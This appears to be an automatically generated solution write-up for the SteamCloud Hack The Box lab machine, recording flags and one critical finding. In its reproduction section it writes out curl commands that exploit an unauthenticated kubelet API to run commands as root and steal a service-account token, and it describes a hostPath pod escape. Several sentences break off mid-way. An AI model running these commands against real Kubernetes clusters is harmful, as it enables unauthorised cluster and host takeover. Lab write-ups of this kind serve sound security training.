# SteamCloud (HTB machine 443)

- **Difficulty** 40 (Easy), Linux
- **Started** 2026-11-27T03:59:33Z, IP `10.129.96.167`
- **ArTeX task** 96
- **User flag** `a7be6e14eef96ebcbd51fcca87782c1a` — accepted
- **Root flag** `67aa1ddd7c5119544411efbd3ed39c3d` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 47 blobs referencing `10.129.96.167`.
- ArTeX task `96`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Unauthenticated kubelet API exec + default SA pod creation leading to full cluster/node takeover (finding #188, `Kubernetes kubelet unauthenticated remote command execution / container escape to host`)

## Evidence-backed expansion

### Enumeration

- Asset: SteamCloud node 10.129.96.167 (single-node minikube, Kubernetes v1.22.3, kubelet on 0.0.0.0:10250). (finding #188)
- Interfaces: (finding #188)
- POST https://10.129.96.167:10250/run/{namespace}/{pod}/{container} — command execution (primary flaw); (finding #188)
- GET https://10.129.96.167:10250/pods, /configz, /metrics, /stats/summary, /healthz — unauthenticated info disclosure; (finding #188)
- https://10.129.96.167:8443 (kube-apiserver) reachable from outside and accepting the in-cluster default SA token for pods/create (secondary flaw / privilege boundary failure). (finding #188)
- Parameters: cmd (form body) on /run; the namespace/pod/container path segments. Any pod on the node is in scope; new pods are in scope because the default SA can create them. (finding #188)
- Versions: kubelet/kube-apiserver v1.22.3 (kubeadm/minikube layout; paths under /var/lib/minikube). (finding #188)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #188 (critical, `Kubernetes kubelet unauthenticated remote command execution / container escape to host`) — Unauthenticated kubelet API exec + default SA pod creation leading to full cluster/node takeover**
- **Attack path:** The kubelet API on https://10.129.96.167:10250 is reachable from the internet with anonymous authentication enabled (authentication.anonymous.enabled=true) and a permissive authorization mode, so POST /run/<ns>/<pod>/<container> executes arbitrary commands as root inside any running container with no credentials. Chaining that with the unauthenticated GET /pods listing (which discloses volume definitions) and the default service-account token readable inside the default/nginx pod — an SA that is allowed to create pods — an attacker can start a new pod with hostPath: / mounted and then use the same kubelet exec to read the host filesystem as root. Both /root/user.txt and /root/root.txt were …
- **Reproduction / commands:** (1) Confirm the kubelet answers anonymously and is configured insecurely: curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' https://10.129.96.167:10250/healthz curl -sk --noproxy '*' https://10.129.96.167:10250/configz | head -c 500 configz shows … (2) Enumerate pods and their volume mounts anonymously (reveals the default/nginx container and its hostPath /opt/flag → /root mount): curl -sk --noproxy '*' https://10.129.96.167:10250/pods (3) Execute a command as root in the nginx container via kubelet: curl -sk --noproxy '*' -X POST https://10.129.96.167:10250/run/default/nginx/nginx -d 'cmd=id' # -> HTTP/2 200 uid=0(root) gid=0(root) groups=0(root) (4) Read the user flag from the host-mounted directory and steal the pod's service-account token: <redacted> -sk --noproxy '*' -X POST https://10.129.96.167:10250/run/default/nginx/nginx -d 'cmd=cat /root/user.txt' # -> <hex omitted> curl -sk --noproxy '*' -X POST …

### Privilege escalation

- **Single recorded finding covers access and escalation (finding #188):** Unauthenticated kubelet API exec + default SA pod creation leading to full cluster/node takeover The kubelet API on https://10.129.96.167:10250 is reachable from the internet with anonymous authentication enabled (authentication.anonymous.enabled=true) and a permissive authorization mode, so POST …
  - Impact/outcome detail: Chaining that with the unauthenticated GET /pods listing (which discloses volume definitions) and the default service-account token readable inside the default/nginx pod — an SA that is allowed to create pods — an attacker can start a new pod with hostPath: / mounted and then use the same kubelet …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 443).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=96` has status `done`, completed `2026-11-27T04:06:21.597956+00:00`.
- Findings recorded for this task: 1 (finding IDs #188).
- Measured impact recorded in finding reports: #188: 1 of 1 anonymous POST /run/default/nginx/nginx requests returned root command output (uid=0(root) gid=0(root) groups=0(root), HTTP/2 200) — no authentication was attempted or required. 8 of 8 pods enumerated anonymously via GET /pods (7 in kube-system, 1 in default), with full …

### Source references

- Queue entry: `notes/queue.json` (id 443, slug `steamcloud-443`, state `solved`, retired `true`).
- Task record: `data/tasks/96/` (6 files; task name `HTB SteamCloud (10.129.96.167)`).
- Local ARTEX task DB findings: #188.
- Captured transcripts: `data/transcripts/conv-189.jsonl`, `data/transcripts/exp96-planner.jsonl`, `data/transcripts/exp96-worker-i1246.jsonl`, `data/transcripts/exp96-worker-i1251.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 47 blobs referencing `10.129.96.167`.
- Historical ARTEX run log: `.work/logs/box-443.log` (main checkout).
